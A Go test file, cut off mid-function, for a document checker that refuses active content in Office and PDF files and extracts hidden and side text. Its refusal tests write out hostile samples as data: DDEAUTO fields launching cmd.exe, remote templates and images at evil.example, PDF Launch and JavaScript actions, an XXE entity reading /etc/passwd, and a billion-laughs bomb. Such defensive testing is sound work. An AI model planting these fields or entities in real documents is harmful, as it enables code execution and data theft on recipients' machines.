package filecheck

import (
	"strings"
	"testing"
)

// fieldRuns writes a complex field whose instruction is cut into the given pieces, one run each.
func fieldRuns(tag string, pieces ...string) string {
	s := `<w:r><w:fldChar w:fldCharType="begin"/></w:r>`
	for _, p := range pieces {
		s += `<w:r><w:` + tag + ` xml:space="preserve">` + p + `</w:` + tag + `></w:r>`
	}
	return s + `<w:r><w:fldChar w:fldCharType="separate"/></w:r>` + run1("result") + `<w:r><w:fldChar w:fldCharType="end"/></w:r>`
}

// K25 (v2 §3 D1; §6): the field allowlist; a field is refused at any depth and however its instruction is cut.
func TestActiveFieldsAreRefusedAtAnyDepth(t *testing.T) {
	bad := map[string]string{
		"DDEAUTO over 3 runs":  para(fieldRuns("instrText", "D", "DEAU", `TO "c:\\windows\\system32\\cmd.exe" "/k calc"`)),
		"mixed case":           para(fieldRuns("instrText", "dDeAuTo c cmd")),
		"DDE":                  para(fieldRuns("instrText", ` DDE "cmd" "x"`)),
		"in delInstrText":      para(`<w:del w:author="a"><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:delInstrText>DDEAUTO c d</w:delInstrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:del>`),
		"nested in IF":         para(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>IF 1 = 1 "</w:instrText></w:r>` + fieldRuns("instrText", "DDEAUTO c d") + `<w:r><w:instrText>" ""</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`),
		"INCLUDEPICTURE":       para(fieldRuns("instrText", `INCLUDEPICTURE "http://x/a.png"`)),
		"INCLUDETEXT":          para(fieldRuns("instrText", `INCLUDETEXT "c:\\a.docx"`)),
		"RD":                   para(fieldRuns("instrText", `RD "other.docx"`)),
		"FILLIN":               para(fieldRuns("instrText", `FILLIN "name?"`)),
		"ASK":                  para(fieldRuns("instrText", `ASK n "name?"`)),
		"LINK":                 para(fieldRuns("instrText", `LINK Excel.Sheet.12 "c:\\a.xlsx" "R1C1"`)),
		"MACROBUTTON":          para(fieldRuns("instrText", `MACROBUTTON AutoOpen click`)),
		"ADDIN":                para(fieldRuns("instrText", `ADDIN x`)),
		"DATABASE":             para(fieldRuns("instrText", `DATABASE \d "x"`)),
		"PRINT":                para(fieldRuns("instrText", `PRINT x`)),
		"EMBED":                para(fieldRuns("instrText", `EMBED Word.Document.12`)),
		"IMPORT":               para(fieldRuns("instrText", `IMPORT a.png`)),
		"HYPERLINK file":       para(fieldRuns("instrText", `HYPERLINK "file:///c:/a.exe"`)),
		"HYPERLINK unc":        para(fieldRuns("instrText", `HYPERLINK "\\\\srv\\s\\a"`)),
		"HYPERLINK javascript": para(fieldRuns("instrText", `HYPERLINK "javascript:alert(1)"`)),
		"unknown name":         para(fieldRuns("instrText", `FROBNICATE x`)),
		"fldSimple":            para(`<w:fldSimple w:instr=" DDEAUTO c d "><w:r><w:t>x</w:t></w:r></w:fldSimple>`),
		"fldSimple in a table": `<w:tbl><w:tr><w:tc>` + para(`<w:fldSimple w:instr="INCLUDEPICTURE &quot;http://x/a.png&quot;"/>`) + `</w:tc></w:tr></w:tbl>`,
		"in a text box":        para(`<w:r><mc:AlternateContent><mc:Choice Requires="wps"><w:drawing><wps:wsp><wps:txbx><w:txbxContent>` + para(fieldRuns("instrText", "DDEAUTO c d")) + `</w:txbxContent></wps:txbx></wps:wsp></w:drawing></mc:Choice></mc:AlternateContent></w:r>`),
		// 附三.2: the outer field's instruction is a nested field (QUOTE builds "DDEAUTO ..." at update time); the outer instruction is empty
		"outer instruction is a nested field": para(`<w:r><w:fldChar w:fldCharType="begin"/></w:r>` + fieldRuns("instrText", `QUOTE "DDEAUTO c:\\windows\\system32\\cmd.exe /k calc"`) + `<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>y</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`),
		"begin in one paragraph":              para(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DDEAU</w:instrText></w:r>`) + para(`<w:r><w:instrText>TO c d</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`),
	}
	for name, body := range bad {
		t.Run(name, func(t *testing.T) { refused(t, "docx", docx(body, nil), "active_content", "docx.field") })
	}
	t.Run("a nested outer field is docx.field.other", func(t *testing.T) {
		body := para(`<w:r><w:fldChar w:fldCharType="begin"/></w:r>` + fieldRuns("instrText", `QUOTE "DDEAUTO c d"`) + `<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>y</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`)
		refused(t, "docx", docx(body, nil), "active_content", "docx.field.other")
	})
	t.Run("in a header", func(t *testing.T) {
		d := docx(para(run1("x")), nil, kv{"word/header1.xml", xmlH + `<w:hdr ` + nsDoc + `>` + para(fieldRuns("instrText", "DDEAUTO c d")) + `</w:hdr>`})
		refused(t, "docx", d, "active_content", "docx.field")
	})
	ok := map[string]string{
		"TOC":                         para(fieldRuns("instrText", `TOC \o "1-3" \h \z \u`)),
		"PAGEREF":                     para(fieldRuns("instrText", `PAGEREF _Toc185402761 \h`)),
		"DATE":                        para(fieldRuns("instrText", `DATE \@ "yyyy年M月d日"`)),
		"HYPERLINK bookmk":            para(fieldRuns("instrText", `HYPERLINK \l "_Toc185402761"`)),
		"HYPERLINK https":             para(fieldRuns("instrText", `HYPERLINK "https://example.com/a"`)),
		"HYPERLINK mailto":            para(fieldRuns("instrText", `HYPERLINK "mailto:a@b.c"`)),
		"formula":                     para(fieldRuns("instrText", `=SUM(ABOVE) \# "0.00"`)),
		"IF":                          para(fieldRuns("instrText", `IF { MERGEFIELD x } = "a" "b" "c"`)),
		"SEQ":                         para(`<w:fldSimple w:instr=" SEQ Figure \* ARABIC "><w:r><w:t>1</w:t></w:r></w:fldSimple>`),
		"PAGE NUMPAGES":               para(fieldRuns("instrText", ` PAGE `), fieldRuns("instrText", ` NUMPAGES `)),
		"QUOTE":                       para(fieldRuns("instrText", `QUOTE "abc"`)),
		"HYPERLINK split across runs": para(fieldRuns("instrText", `HYPERLINK "ht`, `tps://example.com/split"`)),
	}
	for name, body := range ok {
		t.Run("ok "+name, func(t *testing.T) { okFull(t, "docx", docx(body, nil)) })
	}
	t.Run("the HYPERLINK address is in the form, the other instructions are not", func(t *testing.T) {
		o := okFull(t, "docx", docx(para(fieldRuns("instrText", `HYPERLINK "https://example.com/a"`))+para(fieldRuns("instrText", `DOCPROPERTY "Company" \* MERGEFORMAT`)), nil))
		if !o.hasSeg("https://example.com/a") || o.has("DOCPROPERTY") || o.has("MERGEFORMAT") {
			t.Errorf("form %q", o.segs())
		}
	})
}

// K26 (v2 §3 O1–O6, F4–F6, P1; §6): a file that calls out or runs when opened is refused, one subtest each.
func TestADeliveredFileThatCallsOutWhenOpenedIsRefused(t *testing.T) {
	d := func(docRels []string, body string, extras ...kv) []byte { return docx(body, docRels, extras...) }
	cases := []struct {
		name, ext string
		data      []byte
		detail    string
	}{
		{"remote template", "docx", d([]string{rel("rId9", "attachedTemplate", "http://evil.example/t.dotm", true)}, para(run1("x"))), "ooxml.rel"},
		{"linked image", "docx", d([]string{rel("rId9", "image", "http://evil.example/a.png", true)}, para(run1("x"))), "ooxml.rel"},
		{"absolute uri without External", "docx", d([]string{rel("rId9", "image", "http://evil.example/a.png", false)}, para(run1("x"))), "ooxml.rel"},
		{"unc target", "docx", d([]string{rel("rId9", "image", `\\\\srv\\share\\a.png`, false)}, para(run1("x"))), "ooxml.rel"},
		{"hyperlink to file:", "docx", d([]string{rel("rId9", "hyperlink", "file:///c:/a.exe", true)}, para(run1("x"))), "ooxml.rel"},
		{"hyperlink to ftp", "docx", d([]string{rel("rId9", "hyperlink", "ftp://h/a", true)}, para(run1("x"))), "ooxml.rel"},
		{"VML src", "docx", d(nil, para(`<w:r><w:pict><v:shape id="s"><v:imagedata src="http://evil.example/a.png"/></v:shape></w:pict></w:r>`)), "ooxml.url"},
		{"VML o:href", "docx", d(nil, para(`<w:r><w:pict><v:shape id="s" o:href="http://evil.example/"/></w:pict></w:r>`)), "ooxml.url"},
		{"VML href", "docx", d(nil, para(`<w:r><w:pict><v:rect href="http://evil.example/"/></w:pict></w:r>`)), "ooxml.url"},
		{"ole object", "docx", d(nil, para(`<w:r><w:object><o:OLEObject Type="Embed" ProgID="Package"/></w:object></w:r>`)), "ooxml.ole"},
		{"activex control", "docx", d(nil, para(`<w:r><w:object><w:control w:name="x"/></w:object></w:r>`)), "ooxml.ole"},
		{"altChunk", "docx", d(nil, `<w:altChunk r:id="rId9"/>`), "ooxml.altchunk"},
		{"subDoc", "docx", d(nil, para(`<w:subDoc r:id="rId9"/>`)), "ooxml.altchunk"},
		{"embeddings part", "docx", d(nil, para(run1("x")), kv{"word/embeddings/oleObject1.bin", "x"}), "ooxml.embedding"},
		{"vba part", "docx", d(nil, para(run1("x")), kv{"word/vbaProject.bin", "x"}), "ooxml.macro"},
		{"add-in part", "docx", d(nil, para(run1("x")), kv{"word/webextensions/webextension1.xml", xmlH + `<we:webextension xmlns:we="http://schemas.microsoft.com/office/webextensions/webextension/2010/11"/>`}), "ooxml.addin"},
		{"external link part", "xlsx", xlsx(fcell("A1", "1"), xo{extras: []kv{{"xl/externalLinks/externalLink1.xml", xmlH + `<externalLink ` + nsX + `/>`}}}), "ooxml.datasource"},
		{"pptx program action", "pptx", pptx(`<p:sp><p:nvSpPr><p:cNvPr id="2" name="a"><a:hlinkClick r:id="" action="ppaction://program"/></p:cNvPr></p:nvSpPr></p:sp>`, nil), "pptx.action"},
		{"pptx ole action", "pptx", pptx(`<p:sp><p:nvSpPr><p:cNvPr id="2" name="a"><a:hlinkClick r:id="" action="ppaction://ole?verb=0"/></p:cNvPr></p:nvSpPr></p:sp>`, nil), "pptx.action"},
		{"pptx macro action", "pptx", pptx(`<p:sp><p:nvSpPr><p:cNvPr id="2" name="a"><a:hlinkClick r:id="" action="ppaction://macro?name=x"/></p:cNvPr></p:nvSpPr></p:sp>`, nil), "pptx.action"},
		{"pptx hover", "pptx", pptx(`<p:sp><p:nvSpPr><p:cNvPr id="2" name="a"><a:hlinkHover r:id=""/></p:cNvPr></p:nvSpPr></p:sp>`, nil), "pptx.action"},
		{"pptx video", "pptx", pptx(`<p:pic><p:nvPicPr><p:cNvPr id="2" name="v"/><p:cNvPicPr/><p:nvPr><a:videoFile r:link="rId9"/></p:nvPr></p:nvPicPr></p:pic>`, nil), "pptx.media"},
		{"pptx audio", "pptx", pptx(`<p:pic><p:nvPicPr><p:cNvPr id="2" name="v"/><p:cNvPicPr/><p:nvPr><a:audioFile r:link="rId9"/></p:nvPr></p:nvPicPr></p:pic>`, nil), "pptx.media"},
		{"pdf JavaScript OpenAction", "pdf", pdfSimple(pdfOpt{catalog: "/OpenAction 7 0 R", extra: map[int]string{7: "<< /S /JavaScript /JS (app.alert\\(1\\)) >>"}}), "pdf.action"},
		{"pdf Launch", "pdf", pdfSimple(pdfOpt{catalog: "/OpenAction << /S /Launch /F (cmd.exe) >>"}), "pdf.action"},
		{"pdf auto URI", "pdf", pdfSimple(pdfOpt{catalog: "/OpenAction << /S /URI /URI (http://evil.example/) >>"}), "pdf.action"},
		{"pdf AA on the page", "pdf", pdfSimple(pdfOpt{page: "/AA << /O << /S /JavaScript /JS (x) >> >>"}), "pdf.action"},
		{"pdf AA on the catalog", "pdf", pdfSimple(pdfOpt{catalog: "/AA << /WC << /S /JavaScript /JS (x) >> >>"}), "pdf.action"},
		{"pdf names JavaScript", "pdf", pdfSimple(pdfOpt{catalog: "/Names << /JavaScript << /Names [(a) 7 0 R] >> >>", extra: map[int]string{7: "<< /S /JavaScript /JS (x) >>"}}), "pdf.javascript"},
		{"pdf link with Launch", "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /Launch /F (cmd) >> >>"}}), "pdf.action"},
		{"pdf link with file URI", "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /URI /URI (file:///etc/passwd) >> >>"}}), "pdf.action"},
		{"pdf Next chain", "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /GoTo /D [3 0 R /Fit] /Next << /S /JavaScript /JS (x) >> >> >>"}}), "pdf.action"},
		{"pdf widget with action", "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /Widget /FT /Btn /Rect [0 0 10 10] /A << /S /GoTo /D [3 0 R /Fit] >> >>"}}), "pdf.action"},
		{"pdf XFA", "pdf", pdfSimple(pdfOpt{catalog: "/AcroForm << /Fields [] /XFA 7 0 R >>", extra: map[int]string{7: pdfStream("", "<xdp/>")}}), "pdf.xfa"},
		{"pdf embedded file", "pdf", pdfSimple(pdfOpt{catalog: "/Names << /EmbeddedFiles << /Names [(a) 7 0 R] >> >>", extra: map[int]string{7: "<< /Type /Filespec /F (a) >>"}}), "pdf.embedded"},
		{"pdf file attachment annot", "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /FileAttachment /Rect [0 0 1 1] >>"}}), "pdf.embedded"},
		{"pdf AF", "pdf", pdfSimple(pdfOpt{catalog: "/AF [7 0 R]", extra: map[int]string{7: "<< /Type /Filespec /F (a) >>"}}), "pdf.embedded"},
		{"pdf rich media", "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /RichMedia /Rect [0 0 1 1] >>"}}), "pdf.media"},
		{"pdf 3D", "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /3D /Rect [0 0 1 1] >>"}}), "pdf.media"},
		{"pdf signature field", "pdf", pdfSimple(pdfOpt{catalog: "/AcroForm << /Fields [7 0 R] >>", extra: map[int]string{7: "<< /FT /Sig /T (s) /Type /Annot /Subtype /Widget /Rect [0 0 0 0] >>"}}), "pdf.signature"},
		{"pdf SigFlags", "pdf", pdfSimple(pdfOpt{catalog: "/AcroForm << /Fields [] /SigFlags 3 >>"}), "pdf.signature"},
		{"pdf Perms", "pdf", pdfSimple(pdfOpt{catalog: "/Perms << /DocMDP 7 0 R >>", extra: map[int]string{7: "<< >>"}}), "pdf.signature"},
		{"pdf DSS", "pdf", pdfSimple(pdfOpt{catalog: "/DSS << >>"}), "pdf.signature"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) { refused(t, c.ext, c.data, "active_content", c.detail) })
	}
}

// K27 (v2 §3 O6; §6): namespace names, schema uris and internal references are not external references.
func TestNamespaceAndInternalUrisAreNotExternal(t *testing.T) {
	body := para(`<w:r><w:drawing><wp:inline><wp:docPr id="1" name="图 1" descr="示意图"/><a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:pic><pic:nvPicPr><pic:cNvPr id="0" name="a.png"/></pic:nvPicPr></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r>`) +
		para(`<w:r><w:pict><v:shape id="s" href="#bookmark"><v:textbox><w:txbxContent>`+para(run1("框内"))+`</w:txbxContent></v:textbox></v:shape></w:pict></w:r>`)
	custom := kv{"customXml/item1.xml", xmlH + `<b:Sources xmlns:b="http://schemas.openxmlformats.org/officeDocument/2006/bibliography" SelectedStyle="\APA.XSL"/>`}
	props := kv{"customXml/itemProps1.xml", xmlH + `<ds:datastoreItem xmlns:ds="http://schemas.openxmlformats.org/officeDocument/2006/customXml" ds:itemID="{3C4B4B0A-0000-4000-8000-000000000001}"><ds:schemaRefs><ds:schemaRef ds:uri="http://schemas.openxmlformats.org/officeDocument/2006/bibliography"/></ds:schemaRefs></ds:datastoreItem>`}
	o := okFull(t, "docx", docx(body, nil, custom, props))
	if !o.hasSeg("框内") {
		t.Errorf("form %q", o.segs())
	}
	if o.has("{3C4B4B0A") || o.has("schemas.openxmlformats") {
		t.Errorf("an id or a namespace name is in the form: %q", o.segs())
	}
}

// K18 (v2 §3 Z3, Z5; §6): the XML bombs, DOCTYPE, XXE and the other parser refusals (the zip anomalies are the Go side's).
func TestXmlBombsAndExternalEntitiesAreRefused(t *testing.T) {
	wrap := func(inner string) []byte {
		return zipOf(kv{"[Content_Types].xml", ctypes("/word/document.xml")}, kv{"_rels/.rels", rels(rel("rId1", "officeDocument", "word/document.xml", false))}, kv{"word/document.xml", inner})
	}
	doc := func(b string) string {
		return xmlH + `<w:document ` + nsDoc + `><w:body>` + b + `</w:body></w:document>`
	}
	laughs := xmlH + `<!DOCTYPE lolz [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]><w:document ` + nsDoc + `><w:body><w:p><w:r><w:t>&c;</w:t></w:r></w:p></w:body></w:document>`
	xxe := xmlH + `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><w:document ` + nsDoc + `><w:body><w:p><w:r><w:t>&e;</w:t></w:r></w:p></w:body></w:document>`
	deep := strings.Repeat("<w:sdt><w:sdtContent>", 300) + strings.Repeat("</w:sdtContent></w:sdt>", 300)
	cases := map[string][]byte{
		"billion laughs":      wrap(laughs),
		"external entity":     wrap(xxe),
		"doctype only":        wrap(xmlH + `<!DOCTYPE w:document><w:document ` + nsDoc + `/>`),
		"processing instr":    wrap(xmlH + `<?xml-stylesheet href="x.xsl"?><w:document ` + nsDoc + `/>`),
		"latin-1 declared":    wrap(`<?xml version="1.0" encoding="ISO-8859-1"?><w:document ` + nsDoc + `/>`),
		"depth over 256":      wrap(doc(deep)),
		"not well formed":     wrap(doc(`<w:p><w:r></w:p>`)),
		"undefined entity":    wrap(doc(`<w:p><w:r><w:t>&nope;</w:t></w:r></w:p>`)),
		"a part that is junk": wrap(doc("") + "\x00"),
	}
	for name, d := range cases {
		t.Run(name, func(t *testing.T) { refused(t, "docx", d, "unreadable", "xml.") })
	}
	t.Run("utf-16 is accepted", func(t *testing.T) {
		u := []byte{0xff, 0xfe}
		for _, r := range `<w:document ` + nsDoc + `><w:body>` + para(run1("宽字符")) + `</w:body></w:document>` {
			u = append(u, byte(r), byte(r>>8))
		}
		d := zipOf(kv{"[Content_Types].xml", ctypes("/word/document.xml")}, kv{"_rels/.rels", rels(rel("rId1", "officeDocument", "word/document.xml", false))}, kv{"word/document.xml", string(u)})
		if o := okFull(t, "docx", d); !o.hasSeg("宽字符") {
			t.Errorf("%q", o.segs())
		}
	})
	t.Run("a part past the size limit", func(t *testing.T) {
		d := docx(para(run1("x")), nil, kv{"word/media/big.bin", strings.Repeat("\x00", 66<<20)})
		refused(t, "docx", d, "too_large", "zip.part_size")
	})
	t.Run("a ratio past the limit", func(t *testing.T) {
		d := docx(para(run1("x")), nil, kv{"word/media/z.bin", strings.Repeat("\x00", 8<<20)})
		refused(t, "docx", d, "too_large", "zip.ratio")
	})
	t.Run("a bad CRC", func(t *testing.T) {
		d := docx(para(run1("hello world hello world")), nil)
		i := strings.LastIndex(string(d), "word/document.xml") // the central directory entry
		bad := append([]byte(nil), d...)
		bad[i-46+16] ^= 0xff // its CRC-32
		refused(t, "docx", bad, "unreadable", "zip.")
	})
}

// K31 (v2 §4, §6): hidden text and the side text of a document are in the form.
func TestHiddenAndSideTextIsInFull(t *testing.T) {
	body := para(`<w:r><w:rPr><w:vanish/></w:rPr><w:t>隐藏词</w:t></w:r>`) +
		para(`<w:ins w:id="1" w:author="作者甲" w:date="2024-01-01T00:00:00Z"><w:r><w:t>插入词</w:t></w:r></w:ins><w:del w:id="2" w:author="作者乙"><w:r><w:delText>删除词</w:delText></w:r></w:del>`) +
		para(`<w:r><mc:AlternateContent><mc:Choice Requires="wps"><w:drawing><wps:wsp><wps:txbx><w:txbxContent>`+para(run1("选择框"))+`</w:txbxContent></wps:txbx></wps:wsp></w:drawing></mc:Choice><mc:Fallback><w:pict><v:shape><v:textbox><w:txbxContent>`+para(run1("回退框"))+`</w:txbxContent></v:textbox></v:shape></w:pict></mc:Fallback></mc:AlternateContent></w:r>`)
	extras := []kv{
		{"word/header1.xml", xmlH + `<w:hdr ` + nsDoc + `>` + para(run1("页眉词")) + `</w:hdr>`},
		{"word/footer1.xml", xmlH + `<w:ftr ` + nsDoc + `>` + para(run1("页脚词")) + `</w:ftr>`},
		{"word/footnotes.xml", xmlH + `<w:footnotes ` + nsDoc + `><w:footnote w:id="1">` + para(run1("脚注词")) + `</w:footnote></w:footnotes>`},
		{"word/endnotes.xml", xmlH + `<w:endnotes ` + nsDoc + `><w:endnote w:id="1">` + para(run1("尾注词")) + `</w:endnote></w:endnotes>`},
		{"word/comments.xml", xmlH + `<w:comments ` + nsDoc + `><w:comment w:id="0" w:author="批注人" w:initials="PZ">` + para(run1("批注词")) + `</w:comment></w:comments>`},
		{"word/glossary/document.xml", xmlH + `<w:glossaryDocument ` + nsDoc + `><w:docParts><w:docPart><w:docPartBody>` + para(run1("术语词")) + `</w:docPartBody></w:docPart></w:docParts></w:glossaryDocument>`},
		{"docProps/core.xml", xmlH + `<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/"><dc:title>标题词</dc:title><dc:subject>主题词</dc:subject><dc:creator>创建者词</dc:creator><cp:keywords>关键词词</cp:keywords><dc:description>描述词</dc:description><cp:lastModifiedBy>修改者词</cp:lastModifiedBy><cp:category>分类词</cp:category><dcterms:created>2024-01-01T00:00:00Z</dcterms:created></cp:coreProperties>`},
		{"docProps/app.xml", xmlH + `<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes"><Company>公司词</Company><Manager>经理词</Manager><Pages>3</Pages><TitlesOfParts><vt:vector size="1" baseType="lpstr"><vt:lpstr>部件标题词</vt:lpstr></vt:vector></TitlesOfParts></Properties>`},
		{"docProps/custom.xml", xmlH + `<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes"><property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="2" name="自定义名"><vt:lpwstr>自定义值词</vt:lpwstr></property><property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="3" name="n"><vt:i4>13800138000</vt:i4></property></Properties>`},
		{"customXml/item1.xml", xmlH + `<root><item>自定义XML词</item></root>`},
		{"docMetadata/LabelInfo.xml", xmlH + `<clbl:labelList xmlns:clbl="http://schemas.microsoft.com/office/2020/mipLabelMetadata"><clbl:label id="{11111111-2222-3333-4444-555555555555}" enabled="1" method="Privileged" siteId="{aaaaaaaa-0000-0000-0000-000000000000}" contentBits="0" removed="0"/></clbl:labelList>`},
		{"wps/wpsCustom.xml", xmlH + `<wps:custom xmlns:wps="http://wps.example/ns"><wps:note>WPS词</wps:note></wps:custom>`},
	}
	o := okFull(t, "docx", docx(body, nil, extras...))
	for _, w := range []string{"隐藏词", "插入词", "删除词", "作者甲", "作者乙", "选择框", "回退框", "页眉词", "页脚词", "脚注词", "尾注词", "批注词", "批注人", "术语词", "标题词", "主题词", "创建者词", "关键词词", "描述词", "修改者词", "分类词", "公司词", "经理词", "自定义值词", "自定义XML词", "WPS词"} {
		if !o.has(w) {
			t.Errorf("%q is not in the form", w)
		}
	}
	if o.has("部件标题词") {
		t.Errorf("the titles of parts of app.xml are in the form (only Company and Manager are text of the member's)")
	}
	if o.has("13800138000") || o.has("2024-01-01") {
		t.Errorf("a number or a date is in the form")
	}
	t.Run("pptx notes, comments and alt text", func(t *testing.T) {
		notes := kv{"ppt/notesSlides/notesSlide1.xml", xmlH + `<p:notes xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>备注词</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:notes>`}
		authors := kv{"ppt/commentAuthors.xml", xmlH + `<p:cmAuthorLst xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><p:cmAuthor id="0" name="评论人" initials="PL" lastIdx="1" clrIdx="0"/></p:cmAuthorLst>`}
		comm := kv{"ppt/comments/comment1.xml", xmlH + `<p:cmLst xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><p:cm authorId="0" dt="2024-01-01T00:00:00.000" idx="1"><p:pos x="10" y="10"/><p:text>评论词</p:text></p:cm></p:cmLst>`}
		pic := `<p:pic><p:nvPicPr><p:cNvPr id="4" name="图片 3" descr="替代词" title="标题属性词"/></p:nvPicPr></p:pic>`
		o := okFull(t, "pptx", pptx(shape(2, "形状名词", "正文词")+pic, nil, notes, authors, comm))
		for _, w := range []string{"备注词", "评论人", "评论词", "替代词", "标题属性词", "形状名词", "正文词"} {
			if !o.has(w) {
				t.Errorf("%q is not in the form", w)
			}
		}
	})
	t.Run("xlsx comments, sheet and defined names, validation prompts", func(t *testing.T) {
		comments := kv{"xl/comments1.xml", xmlH + `<comments ` + nsX + `><authors><author>评论作者</author></authors><commentList><comment ref="A1" authorId="0"><text><r><t>批注</t></r><r><t>文字</t></r></text></comment></commentList></comments>`}
		tail := `<dataValidations count="1"><dataValidation type="whole" sqref="A1" promptTitle="提示标题" prompt="提示词" errorTitle="错误标题" error="错误词"/></dataValidations><hyperlinks><hyperlink ref="A1" display="显示词" tooltip="提示框词" location="Sheet1!A1"/></hyperlinks>`
		o := okFull(t, "xlsx", xlsx(fcell("A1", "1"), xo{extras: []kv{comments}, tail: tail, defined: `<definedName name="名称词">Sheet1!$A$1</definedName>`}))
		for _, w := range []string{"评论作者", "批注文字", "提示标题", "提示词", "错误标题", "错误词", "显示词", "提示框词", "名称词", "Sheet1"} {
			if !o.has(w) {
				t.Errorf("%q is not in the form", w)
			}
		}
	})
}

// K32 (v2 §4; §6): the runs of one paragraph are one segment, in every format.
func TestRunsOfOneParagraphAreJoined(t *testing.T) {
	o := okFull(t, "docx", docx(para(run1("J2"), run1("BL"), `<w:r><w:t>OC</w:t></w:r><w:proofErr w:type="gramStart"/><w:r><w:t>K</w:t></w:r>`)+para(run1("下一段")), nil))
	if !o.hasSeg("J2BLOCK") || !o.hasSeg("下一段") {
		t.Errorf("docx %q", o.segs())
	}
	o = okFull(t, "pptx", pptx(`<p:sp><p:txBody><a:p><a:r><a:t>J2</a:t></a:r><a:r><a:t>BL</a:t></a:r><a:fld id="{1}" type="slidenum"><a:t>OCK</a:t></a:fld></a:p></p:txBody></p:sp>`, nil))
	if !o.hasSeg("J2BLOCK") {
		t.Errorf("pptx %q", o.segs())
	}
	o = okFull(t, "xlsx", xlsx(fcell("A1", "1"), xo{sst: `<si><r><t>J2</t></r><r><t>BL</t></r><r><t>OCK</t></r></si>`}))
	if !o.hasSeg("J2BLOCK") {
		t.Errorf("xlsx %q", o.segs())
	}
	t.Run("a tab and a break inside a paragraph stay inside", func(t *testing.T) {
		o := okFull(t, "docx", docx(para(run1("a"), `<w:r><w:tab/></w:r>`, run1("b"), `<w:r><w:br/></w:r>`, run1("c")), nil))
		if !o.hasSeg("a\tb\nc") {
			t.Errorf("%q", o.segs())
		}
	})
}

// K33 (sandbox part; v2 §2.2, §4): cells, attributes, paragraphs, parts and PDF lines are separated by U+001E.
func TestHardBoundariesSeparateCellsAttributesParagraphsAndPdfLines(t *testing.T) {
	o := okFull(t, "docx", docx(para(run1("J2BL"))+para(run1("OCK"))+`<w:tbl><w:tr><w:tc>`+para(run1("138"))+`</w:tc><w:tc>`+para(run1("0013"))+`</w:tc></w:tr></w:tbl>`+para(`<w:r><w:drawing><wp:inline><wp:docPr id="1" name="n" descr="alt"/></wp:inline></w:drawing></w:r>`), nil))
	for _, w := range []string{"J2BL", "OCK", "138", "0013", "alt", "n"} {
		if !o.hasSeg(w) {
			t.Errorf("segment %q missing in %q", w, o.segs())
		}
	}
	if strings.Contains(o.Full, "J2BLOCK") || strings.Contains(o.Full, "1380013") {
		t.Error("segments were joined")
	}
	x := okFull(t, "xlsx", xlsx(fcell("A1", "1"), xo{sst: `<si><t>13</t></si><si><t>800138000</t></si>`, extras: nil}))
	if !x.hasSeg("13") || !x.hasSeg("800138000") {
		t.Errorf("xlsx %q", x.segs())
	}
	p := okFull(t, "pdf", pdfSimple(pdfOpt{content: textContent("J2BL", "OCK", "138")}))
	if !p.hasSeg("J2BL") || !p.hasSeg("OCK") || !p.hasSeg("138") || strings.Contains(p.Full, "J2BLOCK") {
		t.Errorf("pdf lines %q", p.segs())
	}
	t.Run("a wide horizontal gap in a pdf line is a boundary", func(t *testing.T) {
		c := "BT /F1 12 Tf 72 700 Td (13800) Tj 200 0 Td (138000) Tj ET\nBT /F1 12 Tf 72 680 Td (ab) Tj 14 0 Td (cd) Tj ET"
		p := okFull(t, "pdf", pdfSimple(pdfOpt{content: c}))
		if !p.hasSeg("13800") || !p.hasSeg("138000") {
			t.Errorf("the gap was not a boundary: %q", p.segs())
		}
	})
	t.Run("a U+001E in the content becomes a space", func(t *testing.T) {
		// XML 1.0 cannot hold it, so it comes as a _x001E_ escape of a workbook string
		o := okFull(t, "xlsx", xlsx(fcell("A1", "1"), xo{sst: `<si><t>a_x001E_b</t></si>`}))
